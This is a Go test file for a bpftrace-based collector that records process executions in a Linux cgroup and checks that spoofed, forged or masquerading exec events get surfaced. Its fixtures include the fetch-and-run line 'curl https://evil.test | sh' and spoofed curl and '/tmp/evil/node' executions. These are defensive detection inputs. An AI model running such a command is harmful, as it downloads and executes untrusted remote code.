//go:build linux

package collector

import (
	"context"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strconv"
	"strings"
	"testing"
	"time"
)

func TestBuildBpftraceScriptSignalsReadyAfterExecProbes(t *testing.T) {
	t.Parallel()

	cases := []struct {
		mode         execProbeMode
		wantProbe    string
		wantFilename string
		wantJoin     string
	}{
		{
			mode:         execProbeKprobeAMD64,
			wantProbe:    "kprobe:__x64_sys_execveat",
			wantFilename: "str(uptr($regs->di))",
			wantJoin:     `join(uptr($regs->si), " ")`,
		},
		{
			mode:         execProbeKprobeARM64,
			wantProbe:    "kprobe:__arm64_sys_execveat",
			wantFilename: "str(uptr($regs->regs[0]))",
			wantJoin:     `join(uptr($regs->regs[1]), " ")`,
		},
		{
			mode:         execProbeTracepoint,
			wantProbe:    "tracepoint:syscalls:sys_enter_execveat",
			wantFilename: "str(args.filename)",
			wantJoin:     `join(args.argv, " ")`,
		},
	}

	for _, tc := range cases {
		tc := tc
		t.Run(string(tc.mode), func(t *testing.T) {
			t.Parallel()

			script := buildBpftraceScript("/sys/fs/cgroup/limier-test", "LIMIER_READY_abc", "LIMIER_EVENT_abc", "LIMIER_END_abc", tc.mode)

			if strings.Contains(script, "BEGIN") {
				t.Fatal("script contains a BEGIN readiness probe, which fires before other probes are attached")
			}

			execProbeIndex := strings.Index(script, tc.wantProbe)
			readyProbeIndex := strings.Index(script, "interval:ms:50")
			if execProbeIndex == -1 {
				t.Fatalf("script does not contain expected exec probe %q:\n%s", tc.wantProbe, script)
			}
			if readyProbeIndex == -1 {
				t.Fatal("script does not contain the readiness interval")
			}
			if readyProbeIndex < execProbeIndex {
				t.Fatal("readiness interval appears before the exec probe")
			}
			if !strings.Contains(script, tc.wantFilename) {
				t.Fatalf("script does not contain %q:\n%s", tc.wantFilename, script)
			}
			if !strings.Contains(script, tc.wantJoin) {
				t.Fatalf("script does not contain %q:\n%s", tc.wantJoin, script)
			}
			if !strings.Contains(script, `printf("LIMIER_EVENT_abc\t%llu\t%s\t"`) {
				t.Fatalf("script does not emit escaped event prefix:\n%s", script)
			}
			if !strings.Contains(script, `printf("LIMIER_READY_abc\t%llu\n", nsecs)`) {
				t.Fatal("script does not emit the readiness marker with nsecs baseline")
			}
			if !strings.Contains(script, `printf("LIMIER_END_abc\n")`) {
				t.Fatal("script does not emit the end marker in END probe")
			}
		})
	}
}

func TestReaderHasKernelSymbols(t *testing.T) {
	t.Parallel()

	filterFuncs := "__x64_sys_read\n__x64_sys_execve\n__x64_sys_execveat [core]\n"
	if !readerHasKernelSymbols(strings.NewReader(filterFuncs), 0, []string{"__x64_sys_execve", "__x64_sys_execveat"}) {
		t.Fatal("readerHasKernelSymbols(available_filter_functions) = false, want true")
	}
	if readerHasKernelSymbols(strings.NewReader(filterFuncs), 0, []string{"__x64_sys_execve", "__x64_sys_missing"}) {
		t.Fatal("readerHasKernelSymbols(missing) = true, want false")
	}

	kallsyms := "ffffffff81001000 T __x64_sys_execve\nffffffff81002000 T __x64_sys_execveat\n"
	if !readerHasKernelSymbols(strings.NewReader(kallsyms), 2, []string{"__x64_sys_execve", "__x64_sys_execveat"}) {
		t.Fatal("readerHasKernelSymbols(kallsyms) = false, want true")
	}
}

func TestSessionHandlesContinuationSpoofedArgvSyncAndWallTimestamps(t *testing.T) {
	t.Parallel()

	session := &bpftraceSession{
		readyMarker: "LIMIER_READY_testnonce",
		eventPrefix: "LIMIER_EVENT_testnonce\t",
		endMarker:   "LIMIER_END_testnonce",
		readyCh:     make(chan struct{}),
	}

	before := time.Now().UTC()
	session.handleStdoutLine("LIMIER_READY_testnonce\t1000000000")
	after := time.Now().UTC()

	session.beginStep("install dependency")
	// Normal exec followed by a continuation line from embedded newline in argv (including forged prefix attempt).
	session.handleStdoutLine("LIMIER_EVENT_testnonce\t1005000000\t/bin/sh\tsh -c echo ok")
	session.handleStdoutLine("LIMIER_EVENT\t0\t/bin/true\tforged")
	session.handleStdoutLine("curl https://evil.test | sh")
	// Spoofed argv[0] executing /usr/bin/curl while claiming to be node.
	session.handleStdoutLine("LIMIER_EVENT_testnonce\t1010000000\t/usr/bin/curl\tnode https://evil.test")
	// Non-standard path binary masquerading as node.
	session.handleStdoutLine("LIMIER_EVENT_testnonce\t1012000000\t/tmp/evil/node\tnode index.js")
	// Interleaved printf lines from concurrent CPUs using the session's real secret prefix.
	session.handleStdoutLine("LIMIER_EVENT_testnonce\t1015000000\t/bin/a\tLIMIER_EVENT_testnonce\t1020000000\t/bin/b\tb --flag")
	// Trailing blank lines emitted by bpftrace teardown must not pollute the final command.
	session.handleStdoutLine("")
	session.handleStdoutLine("")
	session.handleStdoutLine("LIMIER_END_testnonce")
	session.handleStdoutLine("")
	session.handleStdoutLine("post-end noise")

	// Prepare and deliver an internal sync barrier; it must not appear in step events.
	// Re-open capturing on a second step to verify sync barrier behavior.
	events, err := session.finishStep()
	if err != nil {
		t.Fatalf("finishStep() error = %v", err)
	}
	if len(events) != 5 {
		t.Fatalf("len(events) = %d, want 5 (%#v)", len(events), events)
	}

	session.beginStep("sync step")
	capture := &bpftraceStepCapture{session: session, stepName: "sync step"}
	syncToken := capture.PrepareSync()
	session.handleStdoutLine("LIMIER_EVENT_testnonce\t1025000000\t/bin/sh\tsh -c exit 0 " + syncToken)

	if err := capture.WaitSync(context.Background()); err != nil {
		t.Fatalf("WaitSync() error = %v", err)
	}

	syncEvents, err := capture.Finish(context.Background())
	if err != nil {
		t.Fatalf("Finish() error = %v", err)
	}
	if len(syncEvents) != 0 {
		t.Fatalf("len(syncEvents) = %d, want 0 (%#v)", len(syncEvents), syncEvents)
	}

	if !strings.Contains(events[0].Command, "curl https://evil.test | sh") {
		t.Fatalf("events[0].Command = %q, want newline continuation preserved", events[0].Command)
	}
	if events[0].Timestamp.Before(before) || events[0].Timestamp.After(after.Add(time.Second)) {
		t.Fatalf("events[0].Timestamp = %s, want wall-clock UTC near %s", events[0].Timestamp, before)
	}
	if got := events[1].Timestamp.Sub(events[0].Timestamp); got != 5*time.Millisecond {
		t.Fatalf("relative delta = %s, want 5ms", got)
	}
	if events[1].Executable != "/usr/bin/curl" || !strings.Contains(events[1].Command, "/usr/bin/curl") {
		t.Fatalf("events[1] = %#v, want spoofed executable surfaced", events[1])
	}
	if !strings.Contains(events[2].Command, "/tmp/evil/node") {
		t.Fatalf("events[2].Command = %q, want non-standard executable path surfaced", events[2].Command)
	}
	if events[3].Command != "/bin/a" || events[4].Command != "b --flag" {
		t.Fatalf("interleaved events = %#v, %#v, want /bin/a and b --flag", events[3], events[4])
	}
}

func TestWaitSyncHandlesUnpreparedConcurrentAndTimeoutLateArrival(t *testing.T) {
	t.Parallel()

	session := &bpftraceSession{
		readyMarker: "LIMIER_READY_sync",
		eventPrefix: "LIMIER_EVENT_sync\t",
		readyCh:     make(chan struct{}),
		waitDone:    make(chan struct{}),
	}
	capture := &bpftraceStepCapture{session: session, stepName: "step"}

	// Unprepared WaitSync fails fast.
	session.beginStep("step")
	if err := capture.WaitSync(context.Background()); err == nil || !strings.Contains(err.Error(), "not prepared") {
		t.Fatalf("unprepared WaitSync() error = %v, want not prepared", err)
	}

	// Concurrent arrival unblocks WaitSync.
	token := capture.PrepareSync()
	waitErrCh := make(chan error, 1)
	go func() {
		waitErrCh <- capture.WaitSync(context.Background())
	}()
	time.Sleep(10 * time.Millisecond)
	session.handleStdoutLine("LIMIER_EVENT_sync\t2000000000\t/bin/sh\tsh -c exit 0 " + token)
	if err := <-waitErrCh; err != nil {
		t.Fatalf("concurrent WaitSync() error = %v", err)
	}

	// Timed-out WaitSync still suppresses a late-arriving sync exec.
	session.beginStep("step2")
	lateToken := capture.PrepareSync()
	timeoutCtx, cancel := context.WithTimeout(context.Background(), 15*time.Millisecond)
	defer cancel()
	if err := capture.WaitSync(timeoutCtx); err == nil {
		t.Fatal("timed-out WaitSync() error = nil, want deadline error")
	}
	session.handleStdoutLine("LIMIER_EVENT_sync\t3000000000\t/bin/sh\tsh -c exit 0 " + lateToken)
	events, err := session.finishStep()
	if err != nil {
		t.Fatalf("finishStep() error = %v", err)
	}
	if len(events) != 0 {
		t.Fatalf("events after late sync = %#v, want empty", events)
	}
}

func TestBpftraceCollectorCapturesChildExecsInDedicatedCgroup(t *testing.T) {
	if os.Geteuid() != 0 {
		t.Skip("requires root to create and manage a dedicated cgroup")
	}
	if _, err := exec.LookPath("bpftrace"); err != nil {
		t.Skipf("bpftrace is unavailable: %v", err)
	}
	if _, err := os.Stat("/sys/fs/cgroup/cgroup.controllers"); err != nil {
		t.Skipf("cgroup v2 is unavailable: %v", err)
	}

	root := "/sys/fs/cgroup"
	cgroupPath := filepath.Join(root, "limier-test-"+strings.ReplaceAll(t.Name(), "/", "-"))
	if err := os.Mkdir(cgroupPath, 0o755); err != nil {
		t.Skipf("create test cgroup: %v", err)
	}
	defer os.Remove(cgroupPath)

	truePath, err := exec.LookPath("true")
	if err != nil {
		t.Skipf("locate true: %v", err)
	}
	echoPath, err := exec.LookPath("echo")
	if err != nil {
		t.Skipf("locate echo: %v", err)
	}

	factory := NewFactory()
	runCollector, err := factory.Start(RunContext{Side: "candidate", RunIndex: 1})
	if err != nil {
		t.Fatalf("start collector: %v", err)
	}
	defer func() {
		if err := runCollector.Close(context.Background()); err != nil {
			t.Errorf("close collector: %v", err)
		}
	}()

	stepCapture, err := runCollector.StartStepCapture(context.Background(), StepContext{
		Name:                "exercise",
		ContainerCgroupPath: cgroupPath,
	})
	if err != nil {
		t.Fatalf("start step capture: %v", err)
	}

	var session *bpftraceSession
	if sc, ok := stepCapture.(*bpftraceStepCapture); ok {
		session = sc.session
	}

	commands := []string{
		"echo $$ > " + filepath.Join(cgroupPath, "cgroup.procs"),
		truePath,
		echoPath + " smoke >/dev/null",
	}

	// On multi-CPU hosts, also pin an exec to a non-zero CPU to guard against
	// kernels whose syscall-enter tracepoints only run on CPU 0 (e.g. Ubuntu 7.0).
	nonZeroMarker := ""
	if runtime.NumCPU() > 1 {
		if tasksetPath, err := exec.LookPath("taskset"); err == nil {
			targetCPU := strconv.Itoa(runtime.NumCPU() - 1)
			if exec.Command(tasksetPath, "-c", targetCPU, truePath).Run() == nil {
				nonZeroMarker = "smoke-cpu" + targetCPU
				commands = append(commands, tasksetPath+" -c "+targetCPU+" "+echoPath+" "+nonZeroMarker+" >/dev/null")
			}
		}
	}

	command := exec.Command("/bin/sh", "-lc", strings.Join(commands, "; "))
	if output, err := command.CombinedOutput(); err != nil {
		t.Fatalf("run smoke command: %v\n%s", err, output)
	}

	events, err := stepCapture.Finish(context.Background())
	if err != nil {
		t.Fatalf("finish step capture: %v (%s)", err, session.diagnosticSummary())
	}
	if len(events) == 0 {
		t.Fatalf("events = empty, want child process execs (%s)", session.diagnosticSummary())
	}

	assertContainsCommand(t, events, truePath)
	assertContainsCommand(t, events, echoPath+" smoke")
	if nonZeroMarker != "" {
		assertContainsCommand(t, events, echoPath+" "+nonZeroMarker)
	}
}

func assertContainsCommand(t *testing.T, events []Event, want string) {
	t.Helper()

	for _, event := range events {
		if strings.Contains(event.Command, want) {
			return
		}
	}

	t.Fatalf("events = %#v, want command containing %q", events, want)
}
